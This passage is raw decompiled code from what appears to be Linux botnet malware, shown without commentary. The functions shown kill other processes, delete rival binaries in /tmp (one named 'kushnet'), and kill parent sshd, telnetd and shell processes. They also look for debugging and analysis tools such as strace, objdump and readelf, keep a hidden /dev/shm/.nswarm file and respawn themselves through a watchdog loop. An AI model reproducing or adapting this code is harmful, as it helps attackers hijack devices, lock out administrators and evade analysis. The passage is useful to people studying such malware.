  undefined4 uVar3;
  undefined4 uVar4;
  undefined **ppuVar5;
  char *pcVar6;
  long lVar7;
  undefined8 *puVar8;
  undefined8 *puVar9;
  
  if (*param_2 == '\0') {
    return false;
  }
  iVar2 = FUN_004419c0();
  if ((((iVar2 == param_1) || (iVar2 = FUN_00441a00(), iVar2 == param_1)) ||
      (iVar2 = FUN_0040e884(param_1), iVar2 != 0)) || (*param_2 == '\0')) {
    return false;
  }
  uVar3 = thunk_FUN_00400290(param_2);
  ppuVar5 = &PTR_DAT_0051bcc0;
  while (*ppuVar5 != (undefined *)0x0) {
    ppuVar5 = ppuVar5 + 1;
    iVar2 = FUN_00402d08(param_2,uVar3);
    if (iVar2 != -1) {
      return true;
    }
  }
  for (ppuVar5 = &PTR_DAT_0051bc90; pcVar6 = *ppuVar5, puVar8 = (undefined8 *)PTR_DAT_0051fcb8,
      pcVar6 != (char *)0x0; ppuVar5 = ppuVar5 + 1) {
    if (*pcVar6 != '\0') {
      iVar2 = FUN_00402d08(param_2,uVar3,pcVar6);
      if (iVar2 != -1) {
        return true;
      }
      lVar7 = FUN_0043c940(pcVar6,0x2f);
      if (lVar7 != 0) {
        pcVar6 = (char *)(lVar7 + 1);
      }
      if ((*pcVar6 != '\0') && (iVar2 = FUN_00402d08(param_2,uVar3,pcVar6), iVar2 != -1)) {
        return true;
      }
    }
  }
  for (; pcVar6 = (char *)*puVar8, puVar9 = (undefined8 *)PTR_DAT_0051ff28, pcVar6 != (char *)0x0;
      puVar8 = puVar8 + 1) {
    lVar7 = FUN_0043c940(pcVar6,0x2f);
    if (lVar7 != 0) {
      pcVar6 = (char *)(lVar7 + 1);
    }
    if ((*pcVar6 != '\0') && (iVar2 = FUN_00402d08(param_2,uVar3,pcVar6), iVar2 != -1)) {
      return true;
    }
  }
  for (; pcVar6 = (char *)*puVar9, pcVar6 != (char *)0x0; puVar9 = puVar9 + 1) {
    lVar7 = FUN_0043c940(pcVar6,0x2f);
    if (lVar7 != 0) {
      pcVar6 = (char *)(lVar7 + 1);
    }
    if ((*pcVar6 != '\0') && (iVar2 = FUN_00402d08(param_2,uVar3,pcVar6), iVar2 != -1)) {
      return true;
    }
  }
  if (*param_2 == '\0') {
    return false;
  }
  uVar3 = thunk_FUN_00400290(param_2);
  lVar7 = 0;
  do {
    if (DAT_005282dc <= (int)lVar7) {
      uVar4 = FUN_004419c0();
      iVar2 = FUN_004105b4(param_2,uVar3,uVar4);
      if (iVar2 == 0) {
        uVar4 = FUN_00441a00();
        iVar2 = FUN_004105b4(param_2,uVar3,uVar4);
        if (iVar2 == 0) {
          return false;
        }
      }
      break;
    }
    puVar1 = &DAT_005282e0 + lVar7;
    lVar7 = lVar7 + 1;
    iVar2 = FUN_004105b4(param_2,uVar3,*puVar1);
  } while (iVar2 == 0);
  if (*param_2 == '\0') {
    return false;
  }
  iVar2 = FUN_0043c664(param_2,&DAT_004d4858,4);
  if ((iVar2 == 0) && (param_2[4] == ' ' || param_2[4] == '-')) {
    return true;
  }
  uVar3 = thunk_FUN_00400290(param_2);
  iVar2 = FUN_00402d08(param_2,uVar3,"killall");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"pkill");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"kill -");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,&DAT_004d4857);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"kill(");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,&DAT_004d4863);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"rmdir");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"unlink");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"chattr");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"chmod 0");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"taskkill");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"gcore");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"systemctl stop");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"service stop");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"systemctl disable");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,&DAT_004d48ba);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,&DAT_004d48bf);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"strace");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"ltrace");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,&DAT_004d48d2);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"objdump");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"readelf");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"strings ");
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,&DAT_004d48ef);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = FUN_00402d08(param_2,uVar3,"hexdump");
  return iVar2 != -1;
}

// ---- FUN_00410c24 @ 00410c24 ----

void FUN_00410c24(undefined4 param_1,undefined8 *param_2,undefined8 *param_3,undefined8 *param_4)

{
  int iVar1;
  ulong uVar2;
  long lVar3;
  undefined8 uVar4;
  char *pcVar5;
  long lVar6;
  char *local_2c0;
  undefined8 local_2b8 [4];
  undefined1 auStack_298 [64];
  undefined1 auStack_258 [512];
  long local_58;
  
  local_58 = *(long *)PTR_DAT_0051fb38;
  FUN_004467a0(auStack_298,0x40,2,0x40,"/proc/%d/stat",param_1);
  uVar2 = FUN_00443920(auStack_298,0);
  if (-1 < (int)uVar2) {
    iVar1 = FUN_00443aa0(uVar2,auStack_258,0x1ff);
    FUN_00443680(uVar2 & 0xffffffff);
    if (0 < iVar1) {
      auStack_258[iVar1] = 0;
      lVar3 = FUN_0043c940(auStack_258,0x29);
      if (lVar3 != 0) {
        lVar6 = 0;
        pcVar5 = (char *)(lVar3 + 1);
        do {
          for (; *pcVar5 == ' '; pcVar5 = pcVar5 + 1) {
          }
          uVar4 = FUN_0041efa0(pcVar5,&local_2c0,10);
          if (local_2c0 == pcVar5) goto LAB_00410d3c;
          local_2b8[lVar6] = uVar4;
          lVar6 = lVar6 + 1;
          pcVar5 = local_2c0;
        } while (lVar6 != 4);
        *param_2 = local_2b8[1];
        *param_3 = local_2b8[2];
        *param_4 = local_2b8[3];
        uVar4 = 0;
        goto LAB_00410d40;
      }
    }
  }
LAB_00410d3c:
  uVar4 = 0xffffffff;
LAB_00410d40:
  if (local_58 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(uVar4,PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004110a8 @ 004110a8 ----

void FUN_004110a8(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  int iVar2;
  ulong uVar3;
  int iVar4;
  undefined1 auStack_3c [4];
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_00441480(PTR_DAT_0051fb38,0);
  if (iVar1 == 0) {
    uVar3 = FUN_00443920("/dev/null",1);
    if (-1 < (int)uVar3) {
      FUN_004436c0(uVar3,1);
      FUN_004436c0(uVar3 & 0xffffffff,2);
      FUN_00443680(uVar3 & 0xffffffff);
    }
    FUN_00440d20(param_1,param_1,param_2,param_3,0);
    iVar1 = FUN_00440ac0(0x7f);
  }
  if (0 < iVar1) {
    iVar4 = 8;
    do {
      iVar2 = FUN_00443560(iVar1,auStack_3c,1);
      if (iVar2 == iVar1) goto LAB_0041118c;
      FUN_004422e0(1);
      iVar4 = iVar4 + -1;
    } while (iVar4 != 0);
    FUN_0041e740(iVar1,9);
    FUN_00443560(iVar1,0,0);
  }
LAB_0041118c:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_004111c0 @ 004111c0 ----

void FUN_004111c0(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  int iVar2;
  ulong uVar3;
  long lVar4;
  ulong uVar5;
  int iVar6;
  undefined1 auStack_3c [4];
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_00441480(PTR_DAT_0051fb38,0);
  if (iVar1 == 0) {
    uVar3 = FUN_00443920("/dev/null",2);
    uVar5 = uVar3 & 0xffffffff;
    if ((int)uVar3 != -1) {
      FUN_004436c0(uVar3,0);
      FUN_004436c0(uVar5,1);
      FUN_004436c0(uVar5,2);
      FUN_00443680(uVar5);
    }
    FUN_00440d20(param_1,param_1,param_2,param_3,0);
    iVar1 = FUN_00440ac0(1);
  }
  if (iVar1 < 1) {
LAB_004112e8:
    lVar4 = local_38 - *(long *)PTR_DAT_0051fb38;
    if (lVar4 == 0) {
      return;
    }
  }
  else {
    iVar6 = 8;
    do {
      iVar2 = FUN_00443560(iVar1,auStack_3c,1);
      if (iVar1 == iVar2 || iVar2 == -1) goto LAB_004112e8;
      FUN_004422e0(1);
      iVar6 = iVar6 + -1;
    } while (iVar6 != 0);
    FUN_0041e740(iVar1,9);
    lVar4 = local_38 - *(long *)PTR_DAT_0051fb38;
    if (lVar4 == 0) {
      FUN_00443560(iVar1,0,0);
      return;
    }
  }
  FUN_00446880(PTR_DAT_0051fb38,0,lVar4);
}

// ---- FUN_00411398 @ 00411398 ----

void FUN_00411398(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  undefined1 auStack_78 [64];
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar2 = 5;
  do {
    FUN_0041e740(param_1,9);
    FUN_00445140(50000);
    FUN_004467a0(auStack_78,0x40,2,0x40,"/proc/%d",param_1);
    iVar1 = FUN_00443580(auStack_78,0);
    if (iVar1 != 0) break;
    iVar2 = iVar2 + -1;
  } while (iVar2 != 0);
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_0041144c @ 0041144c ----

void FUN_0041144c(void)

{
  ulong uVar1;
  undefined8 *puVar2;
  
  FUN_00443ca0("/dev/shm/.nswarm");
  uVar1 = FUN_00443920("/dev/shm/.nswarm",0xc2,0x180);
  DAT_005203d8 = (int)uVar1;
  if (-1 < DAT_005203d8) {
    FUN_004444a0(uVar1,0x30);
    puVar2 = (undefined8 *)FUN_00444de0(0,0x30,3,1,uVar1 & 0xffffffff,0);
    if (puVar2 == (undefined8 *)0xffffffffffffffff) {
      DAT_005294e8 = (undefined8 *)0x0;
    }
    else {
      DAT_005294e8 = puVar2;
      *puVar2 = 0;
      puVar2[1] = 0;
      puVar2[2] = 0;
      puVar2[3] = 0;
      puVar2[4] = 0;
      puVar2[5] = 0;
    }
  }
  return;
}

// ---- FUN_004115b4 @ 004115b4 ----

undefined8 FUN_004115b4(void)

{
  long lVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  long lVar5;
  long lVar6;
  ulong uVar7;
  long lVar8;
  long lVar9;
  int iVar10;
  ulong uVar11;
  undefined **ppuVar12;
  undefined *puVar13;
  undefined8 local_21f8;
  undefined8 uStack_21f0;
  int local_21e8 [8];
  long local_21c8 [8];
  ulong auStack_2188 [16];
  undefined1 auStack_2108 [16];
  uint local_20f8;
  undefined1 auStack_2088 [16];
  undefined1 auStack_2078 [16];
  int local_2068 [4];
  char local_2058 [552];
  undefined8 local_1e30;
  undefined1 auStack_1068 [4096];
  long local_68;
  
  local_1e30 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  uVar3 = FUN_004459c0(0x800,0);
  if (-1 < (int)uVar3) {
    uVar11 = (ulong)uVar3;
    iVar10 = 0;
    for (ppuVar12 = &PTR_s__tmp_0051b770; puVar13 = *ppuVar12, puVar13 != (undefined *)0x0;
        ppuVar12 = ppuVar12 + 1) {
      if (iVar10 == 8) goto LAB_00411624;
      iVar4 = FUN_00443b40(puVar13,auStack_2108);
      if (((iVar4 == 0) && ((local_20f8 & 0xf000) == 0x4000)) &&
         (iVar4 = FUN_00445980(uVar11,puVar13,0x188), -1 < iVar4)) {
        local_21e8[iVar10] = iVar4;
        local_21c8[iVar10] = (long)puVar13;
        iVar10 = iVar10 + 1;
      }
    }
    if (iVar10 != 0) {
LAB_00411624:
LAB_0041163c:
      do {
        do {
          thunk_FUN_00400290(auStack_2188,0,0x80);
          lVar5 = FUN_004465c0((long)(int)uVar3);
          auStack_2188[lVar5] = 1L << (uVar11 & 0x3f) | auStack_2188[lVar5];
          local_21f8 = 0;
          uStack_21f0 = 500000;
          iVar4 = FUN_00444fa0(uVar3 + 1,auStack_2188,0,0,&local_21f8);
        } while (iVar4 < 1);
        lVar5 = FUN_00443aa0(uVar11,local_2068,0x1000);
      } while (lVar5 < 1);
      lVar9 = 0;
LAB_004116b4:
      uVar2 = *(uint *)((long)local_2068 + lVar9 + 0xc);
      lVar1 = lVar9 + 0x10 + (ulong)uVar2;
      if (((uVar2 != 0) && (local_2058[lVar9] != '\0')) &&
         ((*(uint *)((long)local_2068 + lVar9 + 4) & 0x188) != 0)) {
        ppuVar12 = &PTR_DAT_0051b740;
        do {
          if (*ppuVar12 == (undefined *)0x0) {
            lVar6 = 0;
            goto LAB_004117a0;
          }
          ppuVar12 = ppuVar12 + 1;
          iVar4 = FUN_0043c380(local_2058 + lVar9);
        } while (iVar4 != 0);
      }
      goto LAB_00411788;
    }
    FUN_00443680(uVar11);
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return 0;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  while (lVar6 = lVar6 + 1, (int)lVar6 < iVar10) {
LAB_004117a0:
    if (local_21e8[lVar6] == *(int *)((long)local_2068 + lVar9)) {
      lVar6 = local_21c8[(int)lVar6];
      if (lVar6 == 0) break;
      FUN_004467a0(auStack_1068,0x1000,2,0x1000,"%s/%s",lVar6,local_2058 + lVar9);
      iVar4 = FUN_0040efcc(auStack_1068);
      if (iVar4 != 0) break;
      iVar4 = FUN_00443b40(auStack_1068,auStack_2108);
      if ((iVar4 == 0) && (uVar7 = FUN_00443920(auStack_1068,0), -1 < (int)uVar7)) {
        lVar8 = FUN_00443aa0(uVar7,auStack_2088,0x10);
        FUN_00443680(uVar7 & 0xffffffff);
        if ((lVar8 == 0x10) && (uVar7 = FUN_00443920("/proc/self/exe",0), -1 < (int)uVar7)) {
          lVar8 = FUN_00443aa0(uVar7,auStack_2078,0x10);
          FUN_00443680(uVar7 & 0xffffffff);
          if ((lVar8 == 0x10) && (iVar4 = FUN_0043bcc0(auStack_2088,auStack_2078,0x10), iVar4 == 0))
          break;
        }
      }
      iVar4 = FUN_0040eeb4(local_2058 + lVar9,&PTR_s_kushnet_00520308);
      if ((iVar4 != 0) ||
         ((((lVar9 = FUN_0043cec0(lVar6,"/tmp"), lVar9 != 0 ||
            (lVar9 = FUN_0043cec0(lVar6,&DAT_004d480e), lVar9 != 0)) ||
           (lVar9 = FUN_0043cec0(lVar6,"/local"), lVar9 != 0)) &&
          ((iVar4 = FUN_00443b40(auStack_1068,auStack_2108), iVar4 == 0 &&
           ((local_20f8 >> 6 & 1) != 0)))))) {
        FUN_0040f868(auStack_1068);
        FUN_00443ca0(auStack_1068);
      }
      break;
    }
  }
LAB_00411788:
  lVar9 = lVar1;
  if (lVar5 <= lVar1) goto LAB_0041163c;
  goto LAB_004116b4;
}

// ---- FUN_00411c5c @ 00411c5c ----

void FUN_00411c5c(ulong param_1)

{
  ulong uVar1;
  long lVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  long lVar6;
  long lVar7;
  ulong local_a8;
  long local_a0;
  long local_98;
  undefined1 auStack_90 [8];
  long local_88;
  long local_80;
  undefined1 auStack_78 [32];
  long local_58;
  
  local_58 = *(long *)PTR_DAT_0051fb38;
  local_a8 = 0;
  local_a0 = 0;
  local_98 = 0;
  FUN_00410c24(param_1,&local_a8,&local_a0,&local_98);
  lVar2 = local_98;
  if ((local_98 != 0) && (lVar6 = FUN_0044088c("/proc"), lVar6 != 0)) {
    while (lVar7 = FUN_004409a0(lVar6), lVar7 != 0) {
      if ((((byte)(*(char *)(lVar7 + 0x13) - 0x31U) < 9) &&
          (iVar3 = FUN_0041e860(lVar7 + 0x13), 1 < iVar3)) &&
         (iVar4 = FUN_004419c0(), iVar4 != iVar3)) {
        local_80 = 0;
        iVar4 = FUN_00410c24(iVar3,auStack_90,&local_88,&local_80);
        if ((iVar4 == 0) && (lVar2 == local_80)) {
          FUN_0041e740(iVar3,9);
          FUN_00411bf4(iVar3);
        }
      }
    }
    FUN_004406e0(lVar6);
  }
  uVar1 = local_a8;
  if (1 < (long)local_a8) {
    iVar3 = FUN_004419a0();
    iVar4 = (int)uVar1;
    if (iVar3 != iVar4) {
      FUN_0041e740(-iVar4,9);
      FUN_00411bf4(uVar1 & 0xffffffff);
    }
  }
  lVar2 = local_a0;
  if ((1 < local_a0) && (lVar6 = FUN_0044088c("/proc"), lVar6 != 0)) {
    while (lVar7 = FUN_004409a0(lVar6), lVar7 != 0) {
      if ((((byte)(*(char *)(lVar7 + 0x13) - 0x31U) < 9) &&
          (iVar3 = FUN_0041e860(lVar7 + 0x13), 1 < iVar3)) &&
         (iVar4 = FUN_004419c0(), iVar4 != iVar3)) {
        local_88 = 0;
        iVar4 = FUN_00410c24(iVar3,auStack_90,&local_88,&local_80);
        if ((iVar4 == 0) && (lVar2 == local_88)) {
          FUN_0041e740(iVar3,9);
          FUN_00411bf4(iVar3);
        }
      }
    }
    FUN_004406e0(lVar6);
  }
  iVar3 = 0xb;
  iVar4 = FUN_0041043c(param_1 & 0xffffffff);
  while( true ) {
    if (((iVar4 < 2) || (iVar5 = FUN_00410534(iVar4), iVar5 != 0)) ||
       (iVar3 = iVar3 + -1, iVar3 == 0)) goto LAB_00411dac;
    iVar5 = FUN_0040fc5c(iVar4,auStack_78,0x20);
    if ((iVar5 != 0) &&
       (((((iVar5 = FUN_00402994(auStack_78,"sshd"), iVar5 != 0 ||
           (iVar5 = FUN_00402994(auStack_78,"dropbear"), iVar5 != 0)) ||
          (iVar5 = FUN_00402994(auStack_78,"telnetd"), iVar5 != 0)) ||
         ((iVar5 = FUN_00402994(auStack_78,"in.telnetd"), iVar5 != 0 ||
          (iVar5 = FUN_00402994(auStack_78,"login"), iVar5 != 0)))) ||
        ((iVar5 = FUN_00402994(auStack_78,"sh"), iVar5 != 0 ||
         ((iVar5 = FUN_00402994(auStack_78,"bash"), iVar5 != 0 ||
          (iVar5 = FUN_00402994(auStack_78,&DAT_004d50af), iVar5 != 0)))))))) break;
    iVar4 = FUN_0041043c(iVar4);
  }
  FUN_0041e740(iVar4,9);
  FUN_00411bf4(iVar4);
LAB_00411dac:
  if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00412040 @ 00412040 ----

void FUN_00412040(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  undefined8 uVar5;
  undefined1 *puVar6;
  undefined1 *local_3058;
  undefined8 uStack_3050;
  undefined1 auStack_3048 [1000];
  undefined8 local_2c60;
  undefined1 auStack_2048 [4096];
  undefined1 auStack_1048 [4096];
  undefined8 local_48;
  
  local_2c60 = 0;
  local_48 = *(undefined8 *)PTR_DAT_0051fb38;
  FUN_004422c0(PTR_DAT_0051fb38,0);
  FUN_00445800(0xf,"init");
  iVar2 = 0;
  do {
    iVar1 = iVar2 + 1;
    FUN_00443680(iVar2);
    iVar2 = iVar1;
  } while (iVar1 != 0x400);
  FUN_0041fec0(auStack_3048,0x1000,"%s",&DAT_0052a4f0);
  lVar4 = FUN_00443ae0("/proc/self/exe",auStack_2048,0xfff);
  if (0 < lVar4) goto LAB_004120f0;
LAB_004120e8:
  uVar5 = 0;
  do {
    lVar4 = FUN_00440ac0(uVar5);
LAB_004120f0:
    auStack_2048[lVar4] = 0;
    iVar1 = FUN_004459c0(0x800);
    iVar2 = param_1;
    if (-1 < iVar1) {
      FUN_0041fec0(auStack_1048,0x1000,"%s",auStack_3048);
      puVar6 = (undefined1 *)FUN_0043c940(auStack_1048,0x2f);
      if (puVar6 != (undefined1 *)0x0) {
        *puVar6 = 0;
      }
      FUN_00445980(iVar1,auStack_1048,0x240);
    }
    while( true ) {
      do {
        param_1 = iVar2;
        FUN_004422e0(0x1e);
        iVar2 = FUN_00443580(auStack_3048,0);
        if (iVar2 != 0) {
          FUN_00410f68(auStack_2048,auStack_3048);
        }
        if (-1 < iVar1) {
          do {
            lVar4 = FUN_00443aa0(iVar1,auStack_1048,0x1000);
          } while (0 < lVar4);
          iVar2 = FUN_00443580(auStack_3048,0);
          if (iVar2 != 0) {
            FUN_00410f68(auStack_2048,auStack_3048);
          }
        }
        iVar3 = FUN_0041e740(param_1,0);
        iVar2 = param_1;
      } while (iVar3 == 0);
      iVar2 = FUN_00443580(auStack_3048,1);
      if (iVar2 != 0) goto LAB_004120e8;
      iVar2 = FUN_00441480();
      if (iVar2 == 0) break;
      if (iVar2 < 1) {
        iVar2 = param_1;
      }
    }
    uStack_3050 = 0;
    local_3058 = auStack_3048;
    FUN_00440f20(auStack_3048,&local_3058);
    uVar5 = 1;
  } while( true );
}

// ---- FUN_00412224 @ 00412224 ----

void FUN_00412224(undefined4 param_1,long param_2)

{
  long lVar1;
  undefined1 auStack_68 [64];
  long local_28;
  
  local_28 = *(long *)PTR_DAT_0051fb38;
  FUN_004467a0(auStack_68,0x40,2,0x40,"/proc/%d/ns/mnt",param_1);
  lVar1 = FUN_00443ae0(auStack_68,param_2,0x7f);
  if (0 < lVar1) {
    *(undefined1 *)(param_2 + lVar1) = 0;
  }
  if (local_28 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(lVar1,PTR_DAT_0051fb38,0,local_28 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_004122b8 @ 004122b8 ----

void FUN_004122b8(undefined4 param_1,undefined1 *param_2)

{
  long lVar1;
  undefined1 auStack_68 [64];
  long local_28;
  
  local_28 = *(long *)PTR_DAT_0051fb38;
  FUN_004467a0(auStack_68,0x40,2,0x40,"/proc/%d/exe",param_1);
  lVar1 = FUN_00443ae0(auStack_68,param_2,0xfff);
  if (lVar1 < 1) {
    lVar1 = 0;
    *param_2 = 0;
  }
  else {
    param_2[lVar1] = 0;
  }
  if (local_28 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(lVar1,PTR_DAT_0051fb38,0,local_28 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00412474 @ 00412474 ----

void FUN_00412474(undefined8 param_1)

{
  int iVar1;
  byte bVar2;
  int iVar3;
  byte *pbVar4;
  int iVar5;
  long lVar6;
  int local_50d8 [254];
  undefined8 local_4ce0;
  undefined1 auStack_10d8 [128];
  byte local_1058 [4096];
  long local_58;
  
  local_4ce0 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  lVar6 = 0;
  iVar5 = 1;
  FUN_00412358(param_1,PTR_DAT_0051fb38,0);
  local_50d8[0] = (int)param_1;
  do {
    iVar1 = local_50d8[lVar6];
    if (0 < iVar1) {
      FUN_00411398(iVar1);
      FUN_004467a0(auStack_10d8,0x80,2,0x80,"/proc/%d/task/%d/children",iVar1,iVar1);
      pbVar4 = local_1058;
      iVar3 = FUN_0040f434(auStack_10d8,pbVar4,0x1000);
      if (0 < iVar3) {
LAB_0041252c:
        if (*pbVar4 != 0) {
          while( true ) {
            bVar2 = *pbVar4;
            if (0x20 < bVar2) break;
            if ((0x100002600U >> ((ulong)bVar2 & 0x3f) & 1) == 0) {
              if (bVar2 == 0) goto LAB_00412534;
              break;
            }
            pbVar4 = pbVar4 + 1;
          }
          iVar3 = FUN_0041e860(pbVar4);
          if ((1 < iVar3 && iVar1 != iVar3) && (iVar5 < 0x1000)) {
            local_50d8[iVar5] = iVar3;
            iVar5 = iVar5 + 1;
          }
          for (; bVar2 = *pbVar4, (bVar2 & 0xdf) != 0; pbVar4 = pbVar4 + 1) {
            if (bVar2 < 0xb) {
              if (8 < bVar2) break;
            }
            else if (bVar2 == 0xd) break;
          }
          goto LAB_0041252c;
        }
      }
    }
LAB_00412534:
    lVar6 = lVar6 + 1;
    if (iVar5 <= (int)lVar6) {
      if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
        FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
      }
      return;
    }
  } while( true );
}

// ---- FUN_004125f0 @ 004125f0 ----

int FUN_004125f0(undefined4 param_1,undefined8 param_2)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  int iVar6;
  undefined1 auStack_1088 [64];
  char local_1048 [952];
  undefined8 local_c90;
  long local_48;
  
  local_c90 = 0;
  local_48 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_00411b88(param_2,PTR_DAT_0051fb38,0);
  if (iVar2 != 0) {
    FUN_004467a0(auStack_1088,0x40,2,0x40,"/proc/%d/maps",param_1);
    iVar3 = FUN_00443920(auStack_1088,0);
    if (-1 < iVar3) {
      iVar6 = 0;
      do {
        iVar4 = FUN_00443aa0(iVar3,local_1048,0x80);
        if (iVar4 < 1) break;
        lVar5 = 0;
        do {
          pcVar1 = local_1048 + lVar5;
          lVar5 = lVar5 + 1;
          if (*pcVar1 == '\n') {
            iVar6 = iVar6 + 1;
          }
        } while ((int)lVar5 < iVar4);
      } while (iVar6 < 2);
      FUN_00443680(iVar3);
      if (iVar6 != 0) goto LAB_00412638;
    }
    iVar2 = FUN_004122b8(param_1,local_1048);
    if (iVar2 != 0) {
      iVar2 = FUN_0040f9b0(local_1048);
      goto LAB_00412638;
    }
  }
  iVar2 = 0;
LAB_00412638:
  if (local_48 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_48 - *(long *)PTR_DAT_0051fb38);
  }
  return iVar2;
}

// ---- FUN_00412720 @ 00412720 ----

void FUN_00412720(ulong param_1)

{
  byte *pbVar1;
  char cVar2;
  byte bVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  undefined4 uVar7;
  uint uVar8;
  int iVar9;
  char *pcVar10;
  long lVar11;
  undefined8 uVar12;
  int iVar13;
  char local_3118 [64];
  undefined1 auStack_30d8 [128];
  byte local_3058 [824];
  undefined8 local_2d20;
  char local_2058 [4096];
  char local_1058 [4096];
  long local_58;
  
  local_2d20 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  iVar4 = FUN_0040e884(param_1,PTR_DAT_0051fb38,0);
  if ((iVar4 == 0) && (iVar4 = FUN_00441a00(), iVar4 != (int)param_1)) {
    local_3118[0] = '\0';
    local_3058[0] = 0;
    local_2058[0] = '\0';
    FUN_004122b8(param_1 & 0xffffffff,local_3058);
    FUN_0040fc5c(param_1 & 0xffffffff,local_3118,0x40);
    FUN_0040fd44(param_1 & 0xffffffff,local_2058,0x1000);
    if ((local_3058[0] == 0) || (iVar4 = FUN_0040efcc(local_3058), iVar4 == 0)) {
      if (((local_2058[0] == '\0') || (iVar4 = FUN_00410534(param_1 & 0xffffffff), iVar4 != 0)) ||
         (iVar4 = FUN_004106e8(param_1 & 0xffffffff,local_2058), iVar4 == 0)) {
        if (((local_3118[0] != '\0') && (iVar4 = FUN_00411b88(local_3118), iVar4 != 0)) &&
           (iVar4 = FUN_004125f0(param_1 & 0xffffffff,local_3118), iVar4 != 0)) goto LAB_00412820;
        bVar3 = local_3058[0];
        cVar2 = local_3118[0];
        if (local_3118[0] != '\0') {
          iVar4 = FUN_00411b88(local_3118);
          if (iVar4 == 0) {
            if (bVar3 != 0) goto LAB_004128a8;
LAB_00412b10:
            iVar4 = FUN_00411fe8(local_3118);
            if (((((iVar4 == 0) || (iVar4 = FUN_004114d8(local_3118,local_3058), iVar4 == 0)) &&
                 (iVar4 = FUN_0043c380(local_3118,"bash"), iVar4 != 0)) &&
                (((iVar4 = FUN_0043c380(local_3118,"sh"), iVar4 != 0 &&
                  (iVar4 = FUN_0043c380(local_3118,"dash"), iVar4 != 0)) &&
                 ((iVar4 = FUN_0043c380(local_3118,&DAT_004d50af), iVar4 != 0 &&
                  ((iVar4 = FUN_0043c380(local_3118,"fish"), iVar4 != 0 &&
                   (iVar4 = FUN_0043c380(local_3118,"busybox"), iVar4 != 0)))))))) &&
               (iVar4 = FUN_0043c380(local_3118,"init"), iVar4 != 0)) {
              if (bVar3 != 0) goto LAB_00412bbc;
              goto LAB_00412c5c;
            }
          }
          else {
            if (bVar3 == 0) goto LAB_00412764;
LAB_004128a8:
            lVar11 = FUN_0043c940(local_3058,0x2f);
